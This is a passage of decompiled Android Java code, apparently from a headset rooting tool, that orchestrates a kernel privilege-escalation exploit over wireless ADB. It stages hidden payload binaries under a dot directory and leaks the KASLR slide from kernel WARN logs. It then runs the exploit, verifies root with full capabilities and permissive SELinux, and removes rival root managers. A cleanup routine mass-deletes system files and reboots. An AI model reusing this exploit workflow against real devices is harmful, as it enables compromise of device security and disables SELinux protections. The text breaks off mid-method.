package lol.stripes.groot;

import android.content.ContentResolver;
import android.content.ContentValues;
import android.content.Context;
import android.net.Uri;
import android.os.Environment;
import android.provider.MediaStore;
import android.util.Base64;
import com.trinadhthatakula.wadb.WadbShellResult;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.security.MessageDigest;
import java.security.NoSuchAlgorithmException;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collection;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.Locale;
import java.util.Map;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/* JADX INFO: loaded from: classes.dex */
final class Rooter {
    private static final String BOOT_MARKER = "/data/local/tmp/.sx7k/sxb";
    private static final String DIR = "/data/local/tmp/.sx7k";
    private static final String EXPLOIT_LOG = "/data/local/tmp/.sx7k/sxexp";
    private static final int MAX_TRIES = 5;
    private static final String PROBE = "sxq";
    private static final String PROBE_CMD = "./sxq";
    private static final String PROOF_GREP = "grep -E '^(KASLR_LOGCAT|KASLR slide=|STAGE1_HIT|STAGE1_LEAK|STAGE2_PREP_HIT|STAGE2_FINAL_ARMED|STAGE2_FINAL_HIT|ROOT_RESULT|===== groot payload bridge =====|GROOT_BRIDGE_START|BRIDGE_PID=|uid=0\\(root\\)|BRIDGE_ENFORCE_RAW=|BRIDGE_ENFORCE_AFTER_RAW=|BRIDGE_GETENFORCE=|BRIDGE_GETENFORCE_AFTER=|BRIDGE_CONTEXT=|SESSION_RC=|HIDE_RC=|CapInh:|CapPrm:|CapEff:|CapBnd:|CapAmb:|GROOT_BRIDGE_DONE|EXPLOIT_RC=)' /data/local/tmp/.sx7k/sxexp 2>/dev/null";
    private static final String RUNNER = "sxr";
    private static final String RUNNER_CMD = "./sxr";
    private static final long SLIDE_MASK = 2097151;
    private static final String TMP = "/data/local/tmp";
    private static final int VERIFY_TRIES = 3;
    private static final long MAX_SLIDE = Long.parseUnsignedLong("3f0000000000", 16);
    private static final String OLD_NAME = new String(Base64.decode("bWFnaXNr", 0));
    private static final String LEGACY_FILES = "su su.sxold su.sxnew session.sh guard.sh groot_hide.sh groot_sync.sh singularity_" + OLD_NAME + ".sh groot_boot_marker groot_exploit.log groot_kaslr.log groot_probe groot_run session.log rootbeer_result rootbeer_payload_result rootbeer_guard.log rootbeer_guard.pid rootbeer_guard_policy.sql rootbeer_policy.sql rootbeer_daemon.log rootbeer_daemon.sock rootbeer_daemon.pid rootbeer_daemon_guard.sh rootbeer_session.log librootbeer_su.so asuid submount fixdir rb_daemon rb_su kugel.log kugel.log.prev kugel_q2 ks.log ks_q2.log vec_monitor.log vec_monitor.done sl_" + OLD_NAME + "64 sl_" + OLD_NAME + "boot sl_" + OLD_NAME + "init sl_" + OLD_NAME + "policy sl_busybox sl_stub.apk sl_addon.d.sh sl_app_functions.sh sl_boot_patch.sh sl_util_functions.sh sl_module_installer.sh sl_uninstaller.sh sl_mnt_err sl_preinit_out sl_pol_out sl_pfd_err sl_result sl_pm_out sl_" + OLD_NAME + "_extract .sl_" + OLD_NAME + "_extract su.rootbeer-new su.rootbeer-bak";
    static final String MGR_RE = "'" + OLD_NAME + "|kernelsu|ksunext|sukisu|apatch|supersu|superuser|kingroot|singularity|raspsu|relapse|(^|\\.)kumper(\\.|$)|com\\.kumper\\.stub|com\\.singularity\\.kumper|kingo\\.root|(^|\\.)ksu(\\.|$)|^(tir\\.am\\.isu|com\\.noshufou\\.android\\.su)$'";
    private static volatile String leftover = "";
    static final String[] ASSETS = {"groot_probe", "groot_run", "groot_payload.sh", "groot_hide.sh", "session.sh", "singularity_runtime.sh", "guard.sh", "librootbeer_su.so", "asuid", "submount", "fixdir", "rb_daemon", "rb_su", "sl_core64", "sl_coreboot", "sl_coreinit", "sl_corepolicy", "sl_busybox", "sl_stub.apk", "sl_addon.d.sh", "sl_app_functions.sh", "sl_boot_patch.sh", "sl_util_functions.sh", "sl_module_installer.sh", "sl_uninstaller.sh"};
    private static final String[] EXECUTABLE = {"groot_probe", "groot_run", "groot_payload.sh", "groot_hide.sh", "session.sh", "singularity_runtime.sh", "guard.sh", "asuid", "submount", "fixdir", "rb_daemon", "rb_su", "sl_core64", "sl_coreboot", "sl_coreinit", "sl_corepolicy", "sl_busybox", "sl_addon.d.sh", "sl_app_functions.sh", "sl_boot_patch.sh", "sl_util_functions.sh", "sl_module_installer.sh", "sl_uninstaller.sh"};
    private static final Pattern STAMP = Pattern.compile("^(\\d\\d-\\d\\d \\d\\d:\\d\\d:\\d\\d)");
    private static final Pattern X28 = Pattern.compile("x28:\\s*([0-9a-fA-F]{8,16})");
    private static final Pattern SHA_LINE = Pattern.compile("^([0-9a-fA-F]{64})\\s+(\\S+)$");
    private static final Pattern MARK = Pattern.compile("(?m)^([A-Z_]+)=(.*)$");

    private static final class AlreadyRoot extends Exception {
        private AlreadyRoot() {
        }
    }

    interface Listener {
        void log(String str);
    }

    static final class Result {
        String message;
        boolean ok;

        Result() {
        }
    }

    private static final class Warn {
        int blocks;
        String stamp;
        long x28;

        private Warn() {
            this.stamp = "";
        }
    }

    private Rooter() {
    }

    private static WadbShellResult adb(String str, int i) throws IOException {
        if (Adb.connected() || Adb.ensureConnected(15000L)) {
            return Adb.shell(str, i);
        }
        throw new IOException("No ADB shell. Turn on Wireless debugging on the headset, then press Root again.");
    }

    private static String between(String str, String str2, String str3) {
        Matcher matcher = Pattern.compile("(?s)" + Pattern.quote(str2) + "\\n(.*?)\\n?" + Pattern.quote(str3)).matcher(str);
        return matcher.find() ? matcher.group(1).trim() : "";
    }

    private static void checkCleanState(String str, Map<String, String> map, String str2, Listener listener) throws IOException {
        if (!"Enforcing".equals(map.get("ENFORCE")) || !"1".equals(map.get("ENFORCE_RAW"))) {
            throw new IOException("SELinux is '" + map.get("ENFORCE") + "'. Restart the headset and try again from a fresh boot.");
        }
        for (String str3 : between(str, "PROCS_BEGIN", "PROCS_END").split("\n")) {
            if (str3.contains(RUNNER_CMD) || str3.contains(PROBE_CMD)) {
                throw new IOException("Another fsh probe or exploit is already running. Wait, or restart the headset.");
            }
        }
        if (str2.equals(map.get("APP_BOOT_MARKER"))) {
            String strPreviousAttemptProblem = previousAttemptProblem(map);
            if (!strPreviousAttemptProblem.isEmpty()) {
                throw new IOException("fsh already tried on this boot and " + strPreviousAttemptProblem + ". Restart the headset before a new try.");
            }
            note(listener, "  The last try on this boot failed cleanly. fsh will try again.");
        }
    }

    private static void checkNotRooted(Map<String, String> map, Listener listener) throws AlreadyRoot, IOException {
        if (rootActive(map)) {
            note(listener, "Root is already active on this boot.");
            throw new AlreadyRoot();
        }
    }

    private static void checkProof(String str, long j) throws IOException {
        if (str == null || str.isEmpty()) {
            throw new IOException("No output came back from the exploit.");
        }
        if (!str.contains("GROOT_BRIDGE_DONE rc=0")) {
            if (!str.contains("GROOT_BRIDGE_")) {
                Matcher matcher = Pattern.compile("(?m)^EXPLOIT_RC=([0-9]+)\\s*$").matcher(str);
                if (matcher.find()) {
                    throw new IOException("The exploit exited with code " + matcher.group(1) + " before it started the root script. Last device output:\n" + tail(str, 12));
                }
            }
            throw new IOException("The exploit or its root script did not finish cleanly. Last device output:\n" + tail(str, 12));
        }
        if (!str.contains("SESSION_RC=0")) {
            throw new IOException("The root session finished with an error. Last device output:\n" + tail(str, 12));
        }
        if (!str.contains("STAGE1_LEAK") || !str.contains("STAGE2_FINAL_ARMED")) {
            throw new IOException("The exploit log is missing its stage markers.");
        }
        if (!Pattern.compile("(?m)^KASLR slide=" + Pattern.quote(hex(j)) + " ").matcher(str).find()) {
            throw new IOException("The exploit did not use the slide from the fresh probe (" + hex(j) + ").");
        }
        if (!Pattern.compile("CapEff:\\s*000001ffffffffff").matcher(str).find()) {
            throw new IOException("The root script did not get the full capability set.");
        }
        if (!Pattern.compile("(?m)^BRIDGE_ENFORCE_RAW=0$").matcher(str).find()) {
            throw new IOException("SELinux was not made permissive by the write.");
        }
        if (!Pattern.compile("(?m)^BRIDGE_GETENFORCE_AFTER=Permissive$").matcher(str).find()) {
            throw new IOException("SELinux is not Permissive after the root session.");
        }
    }

    private static String chmodLines(Profile profile) {
        StringBuilder sb = new StringBuilder("cd /data/local/tmp/.sx7k || exit 1\nchmod 755");
        for (String str : EXECUTABLE) {
            sb.append(' ').append(deviceName(profile, str));
        }
        sb.append(" 2>/dev/null\n");
        sb.append("chmod 644 sxl kst 2>/dev/null\n");
        sb.append("chmod 755 ").append(TMP).append('/').append(profile.runner).append(" 2>/dev/null\n");
        return sb.toString();
    }

    private static String combined(WadbShellResult wadbShellResult) {
        String strTrim = wadbShellResult.getStdout() == null ? "" : wadbShellResult.getStdout().trim();
        String strTrim2 = wadbShellResult.getStderr() != null ? wadbShellResult.getStderr().trim() : "";
        return strTrim2.isEmpty() ? strTrim : strTrim + "\n" + strTrim2;
    }

    private static void deleteTree(File file) {
        File[] fileArrListFiles;
        if (file == null || !file.exists()) {
            return;
        }
        if (file.isDirectory() && (fileArrListFiles = file.listFiles()) != null) {
            for (File file2 : fileArrListFiles) {
                deleteTree(file2);
            }
        }
        file.delete();
    }

    static String deroot(Context context) {
        String packageName = context.getPackageName();
        if (!packageName.matches("[a-z][a-z0-9_]*(\\.[a-z][a-z0-9_]*)+$")) {
            return "";
        }
        StringBuilder sb = new StringBuilder();
        sb.append("echo DEROOT_START\n");
        sb.append("for p in $(cat /data/local/tmp/.sx7k/sxgpid 2>/dev/null) $(ps -A -o pid,args 2>/dev/null | awk -v me=$$ '$1 != me && ($2 ~ /^\\/data\\/local\\/tmp\\/[.]sx7k\\/(sxg|sxh|sxs|sxm|sxd)$/ || ($2 == \"sh\" && $3 ~ /^\\/data\\/local\\/tmp\\/[.]sx7k\\/(sxg|sxh|sxs|sxm|sxd)$/)) {print $1}'); do kill -9 \"$p\" 2>/dev/null; done\n");
        sb.append("for p in $(pidof kumperd 2>/dev/null) $(pidof kumper64 2>/dev/null); do kill -9 \"$p\" 2>/dev/null; done\n");
        sb.append("rm -rf /data/adb/kumper 2>/dev/null\n");
        sb.append("for d in modules modules_update post-fs-data.d service.d; do rm -rf \"/data/adb/$d\"/* \"/data/adb/$d\"/.[!.]* \"/data/adb/$d\"/..?* 2>/dev/null; done\n");
        sb.append("rm -f /data/local/tmp/su /data/local/tmp/su.sxold /data/local/tmp/su.sxnew /data/local/tmp/suclone /data/local/tmp/rb /data/local/tmp/rootbeer* /data/stub.apk /cache/kumper.log /cache/kumper.log.bak /cache/*kumper* 2>/dev/null\n");
        sb.append("for n in ksu ksud sukisu susfs ap apd apatch tiramisu riru lspd rasp raspsu relapse kernelsu zygisk; do rm -rf \"/data/adb/$n\" 2>/dev/null; done\n");
        sb.append("for n in ksu sukisu apatch tiramisu rasp relapse riru; do rm -rf /data/local/tmp/\"$n\"* 2>/dev/null; done\n");
        try {
            for (String str : Vault.profileIds()) {
                Profile profile = Vault.profile(context, str);
                if (profile.runner.matches("[A-Za-z0-9._-]{1,48}")) {
                    sb.append("rm -f " + sq("/data/local/tmp/" + profile.runner) + " 2>/dev/null\n");
                }
            }
        } catch (Exception e) {
        }
        sb.append("rm -rf /data/local/tmp/.sx7k 2>/dev/null\n");
        sb.append("setsid sh -c 'sleep 2; pm uninstall " + packageName + " >/dev/null 2>&1 || pm uninstall --user 0 " + packageName + " >/dev/null 2>&1; sleep 3; /system/bin/reboot' >/dev/null 2>&1 < /dev/null &\n");
        sb.append("echo DEROOT_OK\n");
        return Hider.rootScript(sb.toString());
    }

    /* JADX WARN: Can't fix incorrect switch cases order, some code will duplicate */
    /* JADX WARN: Code duplicated, block: B:80:0x0123  */
    static String deviceName(Profile profile, String str) {
        switch (str) {
            case "groot_payload.sh":
                return profile.runner;
            case "groot_probe":
                return PROBE;
            case "groot_run":
                return RUNNER;
            case "groot_hide.sh":
                return "sxh";
            case "session.sh":
                return "sxs";
            case "singularity_runtime.sh":
                return "sxm";
            case "guard.sh":
                return "sxg";
            case "librootbeer_su.so":
                return "sxl";
            case "asuid":
                return "sxu";
            case "submount":
                return "sxv";
            case "fixdir":
                return "sxf";
            case "rb_daemon":
                return "sxd";
            case "rb_su":
                return "sxc";
            case "sl_core64":
                return "k64";
            case "sl_coreboot":
                return "kbt";
            case "sl_coreinit":
                return "kin";
            case "sl_corepolicy":
                return "kpo";
            case "sl_busybox":
                return "kbb";
            case "sl_stub.apk":
                return "kst";
            case "sl_addon.d.sh":
                return "ka1";
            case "sl_app_functions.sh":
                return "ka2";
            case "sl_boot_patch.sh":
                return "ka3";
            case "sl_util_functions.sh":
                return "ka4";
            case "sl_module_installer.sh":
                return "ka5";
            case "sl_uninstaller.sh":
                return "ka6";
            default:
                return str;
        }
    }

    /* JADX WARN: Code duplicated, block: B:131:0x04e5  */
    /* JADX WARN: Code duplicated, block: B:133:0x04ef  */
    /* JADX WARN: Code duplicated, block: B:136:0x04f4 A[LOOP:0: B:15:0x012e->B:136:0x04f4, LOOP_END] */
    /* JADX WARN: Code duplicated, block: B:175:0x04e3 A[SYNTHETIC] */
    /* JADX WARN: Code duplicated, block: B:176:0x0504 A[SYNTHETIC] */
    /* JADX WARN: Code duplicated, block: B:177:0x04f2 A[SYNTHETIC] */
    private static void flow(Context context, Listener listener) throws Exception {
        String str;
        IOException iOException = null;
        String str2;
        int i;
        String str3;
        IOException iOException2;
        int i2;
        String strPrecheck;
        Map<String, String> mapMarkers;
        String strRetryBlock;
        String strWaitForFinish;
        String str4 = "===KERNEL_TAIL===";
        String str5 = " ";
        IOException e = null;
        String strPrecheck2 = precheck();
        Map<String, String> mapMarkers2 = markers(strPrecheck2);
        String orDefault = mapMarkers2.getOrDefault("BOOT_ID", "");
        if (!orDefault.matches("[0-9a-fA-F-]{8,64}")) {
            throw new IOException("Could not read the boot id through ADB.");
        }
        checkNotRooted(mapMarkers2, listener);
        Profile profilePickProfile = pickProfile(context, mapMarkers2.getOrDefault("DEVICE", ""), mapMarkers2.getOrDefault("KERNEL", ""), mapMarkers2.getOrDefault("BUILD", ""));
        checkCleanState(strPrecheck2, mapMarkers2, orDefault, listener);
        note(listener, "  " + profilePickProfile.label() + ", kernel " + profilePickProfile.kernel + ", boot " + orDefault);
        if (!profilePickProfile.build.equals(mapMarkers2.getOrDefault("BUILD", ""))) {
            note(listener, "  Build " + mapMarkers2.getOrDefault("BUILD", "") + " differs from calibrated " + profilePickProfile.build + "; kernel matches, continuing.");
        }
        boolean zEquals = "eureka".equals(profilePickProfile.codename);
        long jCurrentTimeMillis = System.currentTimeMillis();
        note(listener, "== Staging the payload ==");
        File filePrepareStage = prepareStage(context, profilePickProfile);
        String absolutePath = filePrepareStage.getAbsolutePath();
        Map<String, String> mapHashes = hashes(profilePickProfile, filePrepareStage);
        String str6 = ".";
        if (!shellCanRead(absolutePath)) {
            note(listener, "  The ADB shell cannot read fsh's app folder. Copying the payload to Downloads instead.");
            absolutePath = stageToDownloads(context, profilePickProfile);
            if (!shellCanRead(absolutePath)) {
                throw new IOException("The ADB shell cannot read the staged payload files at " + absolutePath + ".");
            }
        }
        stageFiles(listener, profilePickProfile, absolutePath, mapHashes);
        note(listener, "  Staging took " + secs(System.currentTimeMillis() - jCurrentTimeMillis) + " s.");
        int i3 = 1;
        int i4 = 1;
        IOException iOException3 = null;
        while (true) {
            if (i4 <= MAX_TRIES) {
                if (i4 > i3) {
                    note(listener, "== Trying again on this boot (attempt " + i4 + " of 5) ==");
                    pause(250L);
                }
                try {
                    long jCurrentTimeMillis2 = System.currentTimeMillis();
                    note(listener, "== Leaking the KASLR slide with one filter probe ==");
                    try {
                        String strCombined = combined(adb("echo PROBE_START=$(date '+%m-%d %H:%M:%S')\ncd /data/local/tmp/.sx7k || exit 1\ntimeout -k 2 30 ./sxq >sxkas 2>&1\necho FILTERPROBE_RC=$?\necho ===KERNEL_TAIL===\nlogcat -b kernel -d -t 512\n", 45000));
                        String strMarked = marked(strCombined, "FILTERPROBE_RC");
                        try {
                            if (!"0".equals(strMarked)) {
                                throw new IOException("The filter probe did not exit cleanly (FILTERPROBE_RC=" + strMarked + ").");
                            }
                            String strMarked2 = marked(strCombined, "PROBE_START");
                            if (strMarked2.isEmpty()) {
                                throw new IOException("Could not read the probe start time.");
                            }
                            int iIndexOf = strCombined.indexOf(str4);
                            if (iIndexOf >= 0) {
                                strCombined = strCombined.substring(iIndexOf + str4.length());
                            }
                            Warn warn = parseWarn(strCombined);
                            str2 = str4;
                            if (warn.blocks >= 1) {
                                String str7 = str5;
                                try {
                                    if (warn.x28 != 0 && !warn.stamp.isEmpty()) {
                                        if (warn.stamp.compareTo(strMarked2) < 0) {
                                            throw new IOException("The newest probe WARN (" + warn.stamp + ") is older than this probe (" + strMarked2 + ").");
                                        }
                                        long j = warn.x28;
                                        String str8 = warn.stamp;
                                        i = i4;
                                        try {
                                            if (Long.compareUnsigned(j, profilePickProfile.ctype) <= 0) {
                                                throw new IOException("The probe's x28 is below static _ctype.");
                                            }
                                            long j2 = j - profilePickProfile.ctype;
                                            if ((j2 & SLIDE_MASK) != 0) {
                                                throw new IOException("The slide is not 2 MiB aligned (" + hex(j2) + ").");
                                            }
                                            if (j2 != 0) {
                                                str = str6;
                                                try {
                                                    if (Long.compareUnsigned(j2, MAX_SLIDE) <= 0) {
                                                        note(listener, "  fresh WARN at " + str8 + ", x28=" + hex(j) + ", slide=" + hex(j2));
                                                        note(listener, "  Probe took " + secs(System.currentTimeMillis() - jCurrentTimeMillis2) + " s.");
                                                        setBootMarker(listener, orDefault);
                                                        long jCurrentTimeMillis3 = System.currentTimeMillis();
                                                        note(listener, "== Running the exploit ==");
                                                        if (zEquals) {
                                                            try {
                                                                combined(adb("input keyevent 223\nsleep 2\n", 20000));
                                                                note(listener, "  Display put to sleep for the exploit.");
                                                            } catch (IOException sleepError) {
                                                                note(listener, "  Could not put the display to sleep: " + text(sleepError));
                                                            }
                                                        }
                                                        str3 = str7;
                                                        try {
                                                            try {
                                                                String strCombined2 = combined(adb("cd /data/local/tmp/.sx7k || exit 1\nrm -f /data/local/tmp/.sx7k/sxexp\nsetsid sh -c './sxr " + profilePickProfile.args + str3 + Long.toHexString(j2) + " >/data/local/tmp/.sx7k/sxexp 2>&1; echo EXPLOIT_RC=$? >>/data/local/tmp/.sx7k/sxexp' >/dev/null 2>&1 </dev/null &\necho EXPLOIT_STARTED=$!\n", 20000));
                                                                if (!strCombined2.contains("EXPLOIT_STARTED=")) {
                                                                    throw new IOException("Could not start the exploit: " + strCombined2);
                                                                }
                                                                note(listener, "  Exploit started. This can take from a few seconds to a few minutes.");
                                                                note(listener, zEquals ? "  Keep fsh open. The display is asleep for the exploit." : "  Keep fsh open and the headset awake.");
                                                                try {
                                                                    strWaitForFinish = combined(adb("timeout 900 sh -c 'while ! grep -q GROOT_BRIDGE_DONE /data/local/tmp/.sx7k/sxexp 2>/dev/null && ! grep -q EXPLOIT_RC /data/local/tmp/.sx7k/sxexp 2>/dev/null; do sleep 0.2; done'\n" + (zEquals ? "input keyevent 224 >/dev/null 2>&1\n" : "") + "grep -E '^(KASLR_LOGCAT|KASLR slide=|STAGE1_HIT|STAGE1_LEAK|STAGE2_PREP_HIT|STAGE2_FINAL_ARMED|STAGE2_FINAL_HIT|ROOT_RESULT|===== groot payload bridge =====|GROOT_BRIDGE_START|BRIDGE_PID=|uid=0\\(root\\)|BRIDGE_ENFORCE_RAW=|BRIDGE_ENFORCE_AFTER_RAW=|BRIDGE_GETENFORCE=|BRIDGE_GETENFORCE_AFTER=|BRIDGE_CONTEXT=|SESSION_RC=|HIDE_RC=|CapInh:|CapPrm:|CapEff:|CapBnd:|CapAmb:|GROOT_BRIDGE_DONE|EXPLOIT_RC=)' /data/local/tmp/.sx7k/sxexp 2>/dev/null\necho WAIT_DONE\n", 620000));
                                                                } catch (IOException e3) {
                                                                    note(listener, "  ADB link dropped while the exploit ran: " + text(e3));
                                                                    strWaitForFinish = null;
                                                                }
                                                                if (strWaitForFinish == null || !strWaitForFinish.contains("GROOT_BRIDGE_DONE")) {
                                                                    note(listener, "  Reconnecting to the headset to read the result...");
                                                                    strWaitForFinish = waitForFinish(listener);
                                                                }
                                                                wakeDisplay(zEquals);
                                                                checkProof(strWaitForFinish, j2);
                                                                note(listener, "  Exploit and root script took " + secs(System.currentTimeMillis() - jCurrentTimeMillis3) + " s.");
                                                                iOException = null;
                                                            } catch (IOException e4) {
                                                                throw new IOException("Could not start the exploit: " + text(e4));
                                                            }
                                                        } catch (IOException e5) {
                                                            e = e5;
                                                            iOException2 = e;
                                                            wakeDisplay(zEquals);
                                                            i2 = i;
                                                            note(listener, "  Attempt " + i2 + " failed: " + text(iOException2));
                                                            strPrecheck = precheck();
                                                            mapMarkers = markers(strPrecheck);
                                                            if (rootActive(mapMarkers)) {
                                                                iOException = null;
                                                            } else {
                                                                strRetryBlock = retryBlock(strPrecheck, mapMarkers, orDefault);
                                                                if (!strRetryBlock.isEmpty()) {
                                                                    throw new IOException(text(iOException2) + str3 + strRetryBlock);
                                                                }
                                                                if (i2 >= MAX_TRIES) {
                                                                    iOException = iOException2;
                                                                } else {
                                                                    note(listener, "  The headset is still clean. fsh will try again without a restart.");
                                                                    i4 = i2 + 1;
                                                                    iOException3 = iOException2;
                                                                    str5 = str3;
                                                                    str4 = str2;
                                                                    str6 = str;
                                                                    i3 = 1;
                                                                }
                                                            }
                                                        }
                                                    }
                                                } catch (IOException e6) {
                                                    e = e6;
                                                    str3 = str7;
                                                }
                                            }
                                            throw new IOException("The slide is not plausible (" + hex(j2) + ").");
                                        } catch (IOException e7) {
                                            e = e7;
                                            str = str6;
                                            str3 = str7;
                                        }
                                        iOException2 = e;
                                        wakeDisplay(zEquals);
                                        i2 = i;
                                        note(listener, "  Attempt " + i2 + " failed: " + text(iOException2));
                                        try {
                                            strPrecheck = precheck();
                                            mapMarkers = markers(strPrecheck);
                                            if (rootActive(mapMarkers)) {
                                                iOException = null;
                                            } else {
                                                strRetryBlock = retryBlock(strPrecheck, mapMarkers, orDefault);
                                                if (!strRetryBlock.isEmpty()) {
                                                    throw new IOException(text(iOException2) + str3 + strRetryBlock);
                                                }
                                                if (i2 >= MAX_TRIES) {
                                                    iOException = iOException2;
                                                } else {
                                                    note(listener, "  The headset is still clean. fsh will try again without a restart.");
                                                    i4 = i2 + 1;
                                                    iOException3 = iOException2;
                                                    str5 = str3;
                                                    str4 = str2;
                                                    str6 = str;
                                                    i3 = 1;
                                                }
                                            }
                                        } catch (IOException e8) {
                                            throw new IOException(text(iOException2) + " Could not check the headset after the try: " + text(e8));
                                        }
                                    }
                                } catch (IOException e9) {
                                    e = e9;
                                }
                            }
                            throw new IOException("The filter probe produced no fresh process_preds+0x6c8 WARN (blocks=" + warn.blocks + ").");
                        } catch (IOException e10) {
                            e = e10;
                        }
                    } catch (IOException e11) {
                        e = e11;
                    }
                    throw new IOException("Lost the ADB shell during the filter probe: " + text(e));
                } catch (IOException e12) {
                    e = e12;
                    str2 = str4;
                    i = i4;
                    str = str6;
                    str3 = str5;
                }
            } else {
                str = str6;
                iOException = iOException3;
            }
            if (iOException != null) {
                throw new IOException(text(iOException) + " It did not work after 5 tries on this boot. Press Root to try again.");
            }
            note(listener, "== Removing root manager apps ==");
            purgeManagers(listener);
            long jCurrentTimeMillis4 = System.currentTimeMillis();
            note(listener, "== Checking root and the built-in KumperSU runtime ==");
            verify(orDefault, profilePickProfile);
            if (!leftover.isEmpty()) {
                note(listener, "  WARNING: root manager apps could not be removed: " + leftover);
            }
            note(listener, "  Verification took " + secs(System.currentTimeMillis() - jCurrentTimeMillis4) + " s.");
            note(listener, "  uid=0, root context, root daemon running, build " + profilePickProfile.code + str);
            note(listener, "SUCCESS: root is active until the headset restarts.");
            return;
        }
    }

    private static String hashLine(Collection<String> collection) {
        StringBuilder sb = new StringBuilder("sha256sum");
        Iterator<String> it = collection.iterator();
        while (it.hasNext()) {
            sb.append(' ').append(it.next());
        }
        sb.append(" 2>/dev/null\n");
        return sb.toString();
    }

    private static Map<String, String> hashes(Profile profile, File file) throws IOException {
        LinkedHashMap linkedHashMap = new LinkedHashMap();
        for (String str : ASSETS) {
            linkedHashMap.put(deviceName(profile, str), sha256(new File(file, str)));
        }
        return linkedHashMap;
    }

    private static String hex(long j) {
        return "0x" + Long.toHexString(j);
    }

    private static String leftoverNote() {
        if (leftover.isEmpty()) {
            return "";
        }
        return " Some root manager apps could not be removed: " + leftover + ".";
    }

    private static String marked(String str, String str2) {
        Matcher matcher = Pattern.compile("(?m)^" + Pattern.quote(str2) + "=(.*)$").matcher(str);
        return matcher.find() ? matcher.group(1).trim() : "";
    }

    private static Map<String, String> markers(String str) {
        LinkedHashMap linkedHashMap = new LinkedHashMap();
        Matcher matcher = MARK.matcher(str);
        while (matcher.find()) {
            linkedHashMap.put(matcher.group(1), matcher.group(2).trim());
        }
        return linkedHashMap;
    }

    private static void note(Listener listener, String str) {
        if (listener != null) {
            listener.log(str);
        }
    }

    private static Map<String, String> parseHashes(String str) {
        LinkedHashMap linkedHashMap = new LinkedHashMap();
        for (String str2 : str.split("\n")) {
            Matcher matcher = SHA_LINE.matcher(str2.trim());
            if (matcher.find()) {
                String strGroup = matcher.group(2);
                linkedHashMap.put(strGroup.substring(strGroup.lastIndexOf(47) + 1), matcher.group(1).toLowerCase(Locale.US));
            }
        }
        return linkedHashMap;
    }

    private static Warn parseWarn(String str) {
        Warn warn = new Warn();
        String[] strArrSplit = str.split("\n");
        int length = strArrSplit.length;
        boolean z = false;
        boolean z2 = false;
        boolean zContains = false;
        String strGroup = "";
        long unsignedLong = 0;
        for (int i = 0; i < length; i++) {
            String strSubstring = strArrSplit[i];
            if (strSubstring.endsWith("\r")) {
                strSubstring = strSubstring.substring(0, strSubstring.length() - 1);
            }
            if (strSubstring.contains("WARNING: CPU:")) {
                if (z2 && zContains && z && unsignedLong != 0) {
                    warn.blocks++;
                    warn.x28 = unsignedLong;
                    warn.stamp = strGroup;
                }
                zContains = strSubstring.contains("process_preds+0x6c8");
                Matcher matcher = STAMP.matcher(strSubstring);
                strGroup = matcher.find() ? matcher.group(1) : "";
                z = false;
                z2 = true;
                unsignedLong = 0;
            } else if (z2) {
                if (strSubstring.contains("---[ end trace")) {
                    if (zContains && z && unsignedLong != 0) {
                        warn.blocks++;
                        warn.x28 = unsignedLong;
                        warn.stamp = strGroup;
                    }
                    z2 = false;
                } else {
                    boolean z3 = strSubstring.contains("Comm: sxq") ? true : z;
                    Matcher matcher2 = X28.matcher(strSubstring);
                    if (matcher2.find()) {
                        try {
                            unsignedLong = Long.parseUnsignedLong(matcher2.group(1), 16);
                            z = z3;
                        } catch (NumberFormatException e) {
                            z = z3;
                        }
                    } else {
                        z = z3;
                    }
                }
            }
        }
        if (z2 && zContains && z && unsignedLong != 0) {
            warn.blocks++;
            warn.x28 = unsignedLong;
            warn.stamp = strGroup;
        }
        return warn;
    }

    private static void pause(long j) {
        try {
            Thread.sleep(j);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
    }

    private static Profile pickProfile(Context context, String str, String str2, String str3) throws IOException {
        StringBuilder sb = new StringBuilder();
        boolean z = false;
        for (String str4 : Vault.profileIds()) {
            Profile profile = Vault.profile(context, str4);
            if (sb.length() > 0) {
                sb.append("; ");
            }
            sb.append(profile.label()).append(", kernel ").append(profile.kernel);
            if (profile.matches(str, str2, str3)) {
                return profile;
            }
            if (profile.codename.equals(str)) {
                z = true;
            }
        }
        String str5 = "model '" + str + "', build '" + str3 + "', kernel '" + str2 + "'";
        if ("hollywood".equals(str)) {
            throw new IOException("Quest 2 is not supported. fsh only takes root on Quest 3S and Quest 3 headsets with a matching kernel (" + str5 + "). It still works as a root manager on a Quest 2 that is already rooted.");
        }
        if (z) {
            throw new IOException("fsh has no payload for this headset's kernel (" + str5 + "). Included: " + String.valueOf(sb) + ".");
        }
        throw new IOException("fsh has no root payload for this headset (" + str5 + "). It still works as a root manager on any rooted headset. Included: " + String.valueOf(sb) + ".");
    }

    private static String precheck() throws IOException {
        String strShellText = shellText(precheckCmd(), 30000);
        if (strShellText.trim().isEmpty()) {
            throw new IOException("Could not read the headset's properties over ADB.");
        }
        return strShellText;
    }

    private static String precheckCmd() {
        return "echo BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)\necho DEVICE=$(getprop ro.product.device)\necho KERNEL=$(uname -r)\necho BUILD=$(getprop ro.build.version.incremental)\necho SHELL_ID=$(id)\necho ENFORCE=$(getenforce)\necho ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)\necho SU_ID=$(timeout 10 su -c id 2>/dev/null)\necho APP_BOOT_MARKER=$(cat /data/local/tmp/.sx7k/sxb 2>/dev/null)\necho PREV_LOG=$(test -s /data/local/tmp/.sx7k/sxexp && echo 1 || echo 0)\necho PREV_RC=$(grep -o 'EXPLOIT_RC=[0-9]*' /data/local/tmp/.sx7k/sxexp 2>/dev/null | tail -n 1)\necho PREV_BRIDGE=$(grep -cE 'GROOT_BRIDGE_START|GROOT_BRIDGE_DONE|SESSION_RC=|BRIDGE_ENFORCE_RAW=|BRIDGE_GETENFORCE' /data/local/tmp/.sx7k/sxexp 2>/dev/null)\necho PROCS_BEGIN\nps -A -o pid,args\necho PROCS_END\n";
    }

    private static Map<String, String> prepareAndHash(Profile profile, Collection<String> collection) {
        ArrayList arrayList = new ArrayList();
        for (String str : collection) {
            if (!str.equals(profile.runner)) {
                arrayList.add(str);
            }
        }
        try {
